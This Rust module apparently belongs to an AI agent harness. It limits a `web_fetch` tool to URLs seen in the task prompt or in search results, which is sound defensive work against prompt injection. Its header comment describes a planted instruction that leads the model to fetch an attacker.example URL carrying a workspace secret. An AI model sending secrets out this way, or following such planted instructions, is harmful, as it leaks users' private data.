//! Which pages `web_fetch` may open in a headless run: only URLs that appeared in the task
//! prompt or in a search result shown to the model in the same run. A page fetch is a
//! request the model composes, so without this rule a planted instruction could make it
//! fetch `https://attacker.example/?d=<workspace secret>`; with it, the model can only open
//! addresses someone other than the model chose. Redirects from an allowed page are
//! followed (the server of an allowed page could leak by itself anyway).

use std::collections::HashSet;
use std::sync::Mutex;

/// The URLs this run may fetch, normalized (parsed, without fragment).
pub(super) struct SeenUrls {
    urls: Mutex<HashSet<String>>,
}

impl SeenUrls {
    /// Seeded with every http(s) URL written in `text` (the task prompt).
    pub(super) fn from_text(text: &str) -> Self {
        let urls = urls_in(text).filter_map(|u| normalize(&u)).collect();
        Self {
            urls: Mutex::new(urls),
        }
    }

    /// A URL shown to the model in a search result.
    pub(super) fn add(&self, url: &str) {
        if let Some(u) = normalize(url) {
            self.lock().insert(u);
        }
    }

    pub(super) fn allows(&self, url: &str) -> bool {
        normalize(url).is_some_and(|u| self.lock().contains(&u))
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, HashSet<String>> {
        self.urls.lock().unwrap_or_else(|e| e.into_inner())
    }
}

/// Parsed and re-serialized by the WHATWG parser the fetch uses, without the fragment (it is
/// never sent), so `HTTP://Example.com/a#x` and `http://example.com/a` are the same page.
fn normalize(url: &str) -> Option<String> {
    let mut u = reqwest::Url::parse(url.trim()).ok()?;
    if !matches!(u.scheme(), "http" | "https") {
        return None;
    }
    u.set_fragment(None);
    Some(u.into())
}

/// http(s) URLs in free text, without trailing sentence punctuation or closing brackets.
fn urls_in(text: &str) -> impl Iterator<Item = String> + '_ {
    let lower = text.to_ascii_lowercase(); // same byte offsets as `text`
    let starts: Vec<usize> = lower
        .match_indices("http")
        .map(|(i, _)| i)
        .filter(|&i| lower[i..].starts_with("http://") || lower[i..].starts_with("https://"))
        .collect();
    starts.into_iter().map(move |i| {
        let end = text[i..]
            .find(|c: char| c.is_whitespace() || matches!(c, '<' | '>' | '"' | '\'' | '`'))
            .map_or(text.len(), |n| i + n);
        text[i..end]
            .trim_end_matches(['.', ',', ';', ':', '!', '?', ')', ']', '}'])
            .to_string()
    })
}

#[cfg(test)]
#[path = "seen_tests.rs"]
mod tests;
